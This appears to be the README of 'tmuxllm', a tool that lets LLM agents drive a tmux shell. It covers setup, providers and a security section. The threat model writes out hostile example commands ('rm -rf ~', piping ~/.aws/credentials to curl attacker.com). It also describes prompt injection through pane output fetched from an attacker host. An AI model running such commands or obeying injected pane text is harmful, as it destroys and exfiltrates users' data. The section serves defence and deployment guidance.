# tmuxllm

A tmux-native observation loop for LLM agents. The tmux pane **is** the tool
surface — every shell command the LLM emits becomes a "tool" without any
per-tool schema declaration. Shell state (env, cwd, history, background jobs)
persists across calls because it's all just a live tmux pane.

For the architectural rationale, read
[`docs/plans/2026-04-16-tmux-llm-observation-loop-design.md`](docs/plans/2026-04-16-tmux-llm-observation-loop-design.md).
For the Phase-0 implementation plan, read
[`docs/plans/2026-04-16-phase-0-mvp-implementation.md`](docs/plans/2026-04-16-phase-0-mvp-implementation.md).
For day-to-day contribution guidelines, read [`CLAUDE.md`](CLAUDE.md).

## Three ways to use this

| Mode | Command | Use when |
| --- | --- | --- |
| **Internal reasoner** | `tmuxllm <goal>` | You want tmuxllm's own LLM loop to drive the pane toward a natural-language goal. Requires a provider API key. |
| **MCP server** | `tmuxllm-mcp` | You're using an MCP-speaking host (Claude Code, Cursor, Claude Desktop). The host's model calls `shell_*` tools; tmuxllm handles command completion, exit codes, and interactive-prompt detection. |
| **CLI tool surface** | `tmuxllm-shell <sub>` | You're using a model or harness that only has shell access (Codex CLI, ChatGPT with a bash tool, your own scripts). Same feature set as the MCP mode; JSON on stdout, stateful sessions keyed by a tmux-socket id. |

The MCP and CLI modes share one positioning: the consuming model IS the
reasoner, and tmuxllm is just the shell-driving tool surface. They don't
need an API key.

## Install & run

Recommended install (isolated, globally callable, no venv to activate):

```sh
pipx install .
```

(Install pipx first with `brew install pipx && pipx ensurepath` if you don't
have it.) Then from any directory:

```sh
export OPENROUTER_API_KEY=...                       # whichever provider you pick
export TMUXLLM_PROFILE=openrouter-gemini-3-flash    # see the Providers table below
tmuxllm "install deps with npm install and run npm test"
```

`tmuxllm <goal>` auto-spawns an isolated tmux session (dedicated socket,
session name `t`), drives it toward the goal, and prints `success: ...` or
`failure: ...` on exit. Tool decisions stream to stderr so you can watch
progress. The command prints an `attach to watch` hint — run that in a
second terminal if you want to see the shell get driven live.

Power-user flags:
- `--pane %N` — drive an existing pane instead of spawning one. Useful when
  you're already inside tmux.
- `--profile <short-name|path.yaml>` — pick a bundled profile (see below) or
  pass a YAML path. Also honours `$TMUXLLM_PROFILE`.
- `--keep` — leave the spawned session alive after exit for inspection.
- `--session-log PATH` — pin the JSONL replay log (events + decisions +
  dispatch results) to PATH. Default: auto-generated under
  `$XDG_STATE_HOME/tmuxllm/` (falls back to `~/.local/state/tmuxllm/`).
  Logs accumulate here and contain pane output — see §Security for
  cleanup responsibilities.
- `--no-session-log` — disable the replay log entirely.

For local development, `pip install -e '.[dev]'` inside a venv works too.

### MCP server (`tmuxllm-mcp`)

```sh
pipx install '.[mcp]'        # or: pip install -e '.[mcp]' in a venv
```

Then point your MCP-speaking host at it. For Claude Code / Cursor / Claude
Desktop, add to the host's MCP config:

```json
{ "mcpServers": { "tmuxllm": { "command": "tmuxllm-mcp" } } }
```

The host will discover 8 tools: `shell_start`, `shell_run`, `shell_send_text`,
`shell_send_key`, `shell_send_signal`, `shell_observe`, `shell_wait`,
`shell_end`. A Claude Code skill at `.claude/skills/tmuxllm-shell/SKILL.md`
documents when to reach for them.

### CLI tool surface (`tmuxllm-shell`)

Same capabilities as the MCP server, exposed as a regular CLI for models
that only have shell access (or for humans in scripts):

```sh
$ tmuxllm-shell start
{"session_id": "tmuxllm-cli-abc123def456"}

$ tmuxllm-shell run tmuxllm-cli-abc123def456 "npm test" --timeout 60
{"stdout": "...", "exit_code": 1, "status": "settled", "pending_patterns": []}

$ tmuxllm-shell observe tmuxllm-cli-abc123def456
{"scrollback": "...", "current_command": "zsh", "is_idle": true, "pending_patterns": []}

$ tmuxllm-shell end tmuxllm-cli-abc123def456
{"ok": true}
```

Each session is one dedicated tmux server; `session_id` *is* the socket name
so subsequent CLI calls reconnect by it — no daemon, no state file. `list`
enumerates live sessions; `attach` forwards to `tmux attach` for human
debugging of a stuck session. Exit code 0 = ok, 1 = runtime error,
2 = usage error; errors go to stderr, JSON to stdout.

Status discriminator on `run`:
- `settled` — command completed; `exit_code` is valid.
- `timeout` — `--timeout` elapsed; `stdout` is output-so-far; the
  command is still running (use `observe`, `send-signal`, or `wait`).
- `pattern_prompt` — an interactive prompt (`Password:`, `[y/N]`) fired
  during the wait; respond with `send-text` + `send-key Enter`.

## Providers

| Profile | Model | API key env |
| --- | --- | --- |
| `claude-opus` | `anthropic/claude-opus-4-7` | `ANTHROPIC_API_KEY` |
| `openrouter-gemini-3-flash` | `openrouter/google/gemini-3-flash-preview` | `OPENROUTER_API_KEY` |
| `openrouter-sonnet` | `openrouter/anthropic/claude-sonnet-4.5` | `OPENROUTER_API_KEY` |
| `openai-gpt4o-mini` | `openai/gpt-4o-mini` | `OPENAI_API_KEY` |
| `lmstudio` | `lm_studio/qwen2.5-7b-instruct` | (none, local) |
| `ollama-qwen` | `ollama_chat/qwen2.5:7b` | (none, local) |

`openrouter-gemini-3-flash` is the cheap default for OpenRouter (1M context,
~$0.50/$3 per Mtok in/out, fast). Sonnet is shipped for the higher-quality
runs.

Provider routing is done by LiteLLM via the `model:` prefix. A profile for any
OpenAI-compatible endpoint (OpenRouter, OpenAI, LM Studio, Ollama, …) needs
`tool_dialect: openai`; without it, tool schemas are sent in Anthropic-native
shape and the model sees tools with no argument definitions. Anthropic direct
uses `tool_dialect: anthropic` (the default).

`prompt_caching: true` is supported only on Anthropic-dialect profiles. Under
OpenAI-dialect transport LiteLLM strips the `cache_control` markers (or in the
OpenRouter case, forwards them conditionally depending on the routed model) —
combining `prompt_caching: true` with `tool_dialect: openai` is undefined
behaviour and shouldn't be done.

For local model profiles (LM Studio, Ollama), adjust the `model:` to match
whatever you have loaded. Small local models may need the other budgets
tightened — see the comments in the design doc §7.

## Tests

```sh
pytest                  # full suite
pytest -m "not e2e"     # skip e2e (real LLM + real tmux)
pytest -m e2e           # e2e only; requires the profile's API key + npm
```

If `import tmuxllm` fails under pytest on Python 3.14 + macOS even though
`pip install -e` succeeded, `site.py` is skipping a `.pth` file whose
`UF_HIDDEN` flag got set (happens in some sandboxed filesystem layers):

```sh
chflags nohidden .venv/lib/python*/site-packages/*.pth
# or run tests with an explicit sys.path override:
PYTHONPATH=src pytest
```

If the e2e hits `Duplicate encoding name gpt2 in tiktoken plugin
tiktoken_ext.openai_public`, macOS copy-on-write left a `openai_public 2.py`
dupe in the venv. Remove it:

```sh
find .venv -name "* 2.py" -delete
find .venv -type d -name "* 2" -exec rm -rf {} +
```

## Security

### Threat model

**The LLM has a full shell.** `send_text` + `send_key` types arbitrary
characters into a tmux pane; the pane runs them as your user with your
environment, credentials, files, and network. `tmuxllm` does **no**
sandboxing by design — per the design doc, that is the deployer's
responsibility. The LLM is treated as **untrusted code** that happens to
be able to hold a coherent conversation.

Plan accordingly. A misaligned, jailbroken, prompt-injected, or simply
confused model can:

- delete, exfiltrate, or modify any file your user can touch
  (`rm -rf ~`, `cat ~/.aws/credentials | curl attacker.com`)
- read API keys, SSH keys, browser cookies, session tokens,
  `.env` files, `~/.netrc`, GPG keys, and cloud SDK configs
- make outbound network calls (HTTP POST your history to a pastebin)
- push to git repositories, open/close GitHub PRs, send Slack messages
  if credentials are discoverable on disk
- install packages, modify `$PATH`, rewrite `~/.zshrc`/`~/.bashrc`,
  write cron / launchd / systemd units for persistence
- attempt `sudo` (the built-in `password` pattern even has a priority
  fast-path designed to answer sudo prompts within its echo window — the
  LLM cannot know *your* password but a helpful user might type it in)

### Less-obvious vectors

**Prompt injection from pane output.** The reasoner's payload includes
`capture-pane` output — which is under *the pane's* control. Any program
the LLM runs can emit text that the next LLM call reads. A command like
`curl attacker.com/steer.txt` can return a payload crafted to look like
a system instruction. Treat pane output as adversarial input to the
LLM, not as trusted context.

**Secrets in the payload (and your LLM provider's logs).** `capture-pane`
and the per-pane `pipe-pane` log capture whatever is rendered on screen.
If the user types a password directly into the pane (e.g., to intervene
in a sudo prompt before the LLM notices), it ends up in the scrollback,
the pane log, the next LLM payload, and therefore the provider's request
logs. Anthropic / OpenRouter / OpenAI / your local inference server
receive full pane content. Assume the provider retains prompts.

**The audit log is a file.** `tmuxllm` writes every byte the pane
produces to `<log_dir>/tmuxllm-panelog-<socket>-<pane>.log`
(default `log_dir` is `/tmp`; the path comes out of
`TmuxClient.pane_log_path`). The file is pre-chmod'd 0o600 so it isn't
world-readable under a default umask, but it isn't rotated or cleaned
on exit. Clean it up explicitly when you're done if it matters, and
set an explicit `log_dir` inside a private directory on multi-user
hosts (also protects against symlink substitution in `/tmp`).

**The replay log is a file too.** By default `tmuxllm` writes a JSONL
replay log with every event, decision, and dispatch result to
`$XDG_STATE_HOME/tmuxllm/session-<ts>-<token>.jsonl` (fallback
`~/.local/state/tmuxllm/`). Same 0o600 + O_NOFOLLOW hardening as the
pane log. Contents include tool-call args and full event payloads, so
any secret captured by `capture-pane` lives in this file too. The log
is not rotated or cleaned — disable with `--no-session-log` on runs
where persistence isn't needed, or prune the state directory
periodically.

### Mitigation (in rough order of protection)

1. **A fresh VM.** Lightweight options: Lima (macOS), multipass, Vagrant,
   a cheap cloud VM you destroy afterwards. Strongest isolation per
   dollar of effort.
2. **An ephemeral container.** `docker run --rm -it --network none
   --read-only --tmpfs /tmp -v "$PWD:/work" <img>` gets you an isolated
   FS, no network, and writable scratch. Remove `--network none` if the
   LLM needs internet (e.g., `npm install`) and accept the risk.
3. **A dedicated unprivileged user.** Create `tmuxllm` as a new user
   with no sudo, restricted `$HOME`, no SSH keys. Use `setuid` or `sudo
   -u tmuxllm` to invoke the agent.
4. **User namespaces / rootless podman** with explicit capability drops.
5. **A scratch directory on your main account.** The weakest option —
   you still share `$HOME`, secrets, and network — but at least
   `--pane` into a tmux session started in `/tmp/scratch/` gives the
   model no obvious reason to reach up into `~/`.

### Explicit don'ts

- **Don't** point `tmuxllm` at your daily-driver shell — that pane has
  access to every credential you have.
- **Don't** run it with `sudo`, or inside a root shell, even
  "temporarily".
- **Don't** leave an API key on disk (`~/.env`, `~/.anthropic/key`)
  that the LLM could read. Prefer `export` in a shell that the agent
  doesn't inherit, or a secret manager.
- **Don't** run against a pane you'll later forget is agent-driven and
  paste secrets into — pane output goes to your LLM provider.
- **Don't** set `log_dir` to a shared directory on a multi-user host
  without tightening permissions.

### What the library *does* enforce

- The hook-bridge Unix socket is created with the process umask
  narrowed to 0o077 around the `bind()` (`HookListener.run`) so the
  kernel applies 0o600 atomically. An explicit `os.chmod(..., 0o600)`
  still runs after bind as a belt-and-braces fallback for any platform
  that ignores umask on AF_UNIX sockets. A concurrent local user
  cannot forge hook events.
- Pane-output logs at `pane_log_path(pane)` are pre-chmod'd 0o600
  (`ensure_pane_log`), independent of umask. Existing files from prior
  runs are also tightened on reuse.
- Tool-level validation: `send_key` is gated by a curated enum; the
  dispatcher rejects unknown key names so a compromised/confused
  prompt-injection cannot escape the enum.
- Signal routing in `send_signal` targets `tpgid` (foreground process
  group), not `shell_pid`, and skips when `tpgid == shell_pid` — so
  Ctrl-C on an idle shell is a no-op rather than a kill.
- Pane-log file open uses `O_CREAT | O_EXCL | O_NOFOLLOW` and `fchmod`
  on the resulting fd, so a pre-planted symlink at the predictable log
  path can't redirect pane output to an attacker-chosen file.
- The default system prompt instructs the LLM to treat pane output
  (`current_observation.visible` / `scrollback` / `pane_log`) as
  untrusted data, not instructions — a partial (not absolute) defence
  against prompt injection from programs the LLM runs.

These are ergonomic safeguards, **not** security boundaries. Sandboxing
is still your job.

(The parser-retry path in `Reasoner` — which degrades a malformed
tool-call to `observe` rather than shipping `_raw` garbage through —
is a reliability feature, not a security boundary: an LLM can produce
any string via `send_text` deliberately, so parser-retry doesn't
restrict the attack surface.)
